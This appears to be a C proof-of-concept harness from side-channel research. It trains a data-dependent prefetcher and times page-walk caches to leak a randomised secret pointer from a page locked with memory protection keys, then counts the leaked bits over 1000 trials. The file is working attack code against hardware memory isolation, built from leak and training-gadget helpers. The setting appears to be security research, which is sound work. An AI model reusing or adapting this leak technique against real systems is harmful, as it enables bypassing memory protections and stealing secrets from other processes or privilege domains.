#include "pwsc.h"
#include "mapping.h"
#include "bunnyhop.h"
#include "leak.h"
#include "util.h"
#include <string.h> 
#include <time.h>
#include <sys/mman.h>
#include <err.h>

extern bhfunc training_gadget;
extern bhfunc_load load_gadget_ddp; 
extern uint64_t **training_aop; 
extern uint64_t *test_aop;
extern uint64_t *garbage_aop;

extern uint64_t noise_filter[64];

int status; 
int superviser_pkey;

/* GLOBAL DDP RESET ITEMS */
extern bhfunc ddp_eviction_gadgets[NUM_DDP_EVICTION_ITEMS];
extern uint64_t *ddp_eviction_aop[NUM_DDP_EVICTION_ITEMS];

uint64_t setup_trigger(uint64_t target, uint64_t phase, uint64_t __trash) {
	reset_ddp_hist(load_gadget_ddp, garbage_aop);
	_mm_mfence();

	if(phase)
		__trash = training_gadget((uint64_t *)training_aop, TRAINING_SIZE, __trash, 1); 
    return __trash; 
}

// Exposed protected supervisor function
uint64_t trigger(uint64_t target, uint64_t phase, uint64_t __trash) {

	// Enable access 
	status = pkey_set(superviser_pkey, 0);
    if (status)
        err(EXIT_FAILURE, "Failed to open supervisor page");

	load_gadget_ddp(test_aop, phase);

	// disable access 
	status = pkey_set(superviser_pkey, PKEY_DISABLE_ACCESS);
    if (status)
        err(EXIT_FAILURE, "Failed to protect supervisor page");

	__trash = c_sleep(1500, __trash);
    return __trash; 
}

uint64_t leak_u64(uint64_t target_address) {
    uint64_t init_noise_filter[64] = {0};
	init_noise_filter[2] = 2; 
	// init_noise_filter[VPN3_TO_CACHE_LINE(target_address)] = 1; 
	init_noise_filter[VPN2_TO_CACHE_LINE(target_address)] = 2; 
	init_noise_filter[VPN1_TO_CACHE_LINE(target_address)] = 2; 
	init_noise_filter[PO_TO_CACHE_LINE(target_address)] = 2; 
    struct bit_map *ans = leak_addr_range(target_address, target_address + 1, 1, init_noise_filter, 0); 
    return get_cur_ptr(ans); 
}

int main(void) {

	uint64_t __trash = 0; 

	// init bunnyhop 
	init_bunnyhop(); 
	pin_cpu(5);

	// find ptr_under_test
	srand(time(0));

	// init PWSC 
	uint64_t init_pwc_evict_set[MAX_PAGE_LEVELS] = {4096, 56, 24, 12};
	pwsc_init_reset(setup_trigger, NULL, trigger, init_pwc_evict_set, THRESHOLD_FAST, NUM_TRIALS_FAST); 

	/* MEASUREMENTS START HERE */
	uint64_t correct_vpn = 0;
	uint64_t total = 0; 

	// Set PKEY 
    superviser_pkey = pkey_alloc(0, 0); // for first page 
    if (superviser_pkey == -1)
        err(EXIT_FAILURE, "pkey_alloc supervisor_pkey");

	// Set pkeys 
    status = pkey_mprotect(((uint64_t) test_aop), getpagesize(), PROT_READ | PROT_WRITE, superviser_pkey);
    if (status == -1)
        err(EXIT_FAILURE, "pkey_mprotect supervisor page failed");

	// Set our page to free access 
    status = pkey_set(superviser_pkey, PKEY_DISABLE_ACCESS);
    if (status)
        err(EXIT_FAILURE, "Failed to protect supervisor page");

	// timing loop
    struct timespec tstart={0,0}, tend={0,0};
    clock_gettime(CLOCK_MONOTONIC, &tstart);
    asm volatile("");
	for(uint64_t i = 0; i < 1000; i++) {

		if(i % 100 == 0) {
			fprintf(stderr, "CHECK UP AT 100\t\ti is %llu\n", i);
			fprintf(stderr, "Correct_vpn: %llu\nTotal: %llu\n", correct_vpn, total);
		}

		// Test infrastructure to randomize the secret 
		status = pkey_set(superviser_pkey, 0);
		test_aop[SECRET_LOC_IN_TEST_AOP] = ZERO_TOP(((((uint64_t)rand())<<(32ULL)) + ((uint64_t)rand())));
		uint64_t *secret = (test_aop[SECRET_LOC_IN_TEST_AOP]) & ~(0b111111);
		status = pkey_set(superviser_pkey, PKEY_DISABLE_ACCESS);

		// get secret 
		uint64_t guess = leak_u64(test_aop);

		// Check 
		// fprintf(stderr, "FOUND %llu\n", bit_accuracy_checker(guess, secret) - 16 - 6);
		correct_vpn += bit_accuracy_checker(guess, secret) - 16 - 6;  // sign ext + CO of PO
		total += 42; 
	}
	asm volatile("");
    clock_gettime(CLOCK_MONOTONIC, &tend);
    fprintf(stderr, "some_long_computation took about %.5f seconds\n",
           ((double)tend.tv_sec + 1.0e-9*tend.tv_nsec) - 
           ((double)tstart.tv_sec + 1.0e-9*tstart.tv_nsec));

	fprintf(stderr, "Correct_vpn: %llu\nTotal: %llu\n", correct_vpn, total);

	return 1; 
}
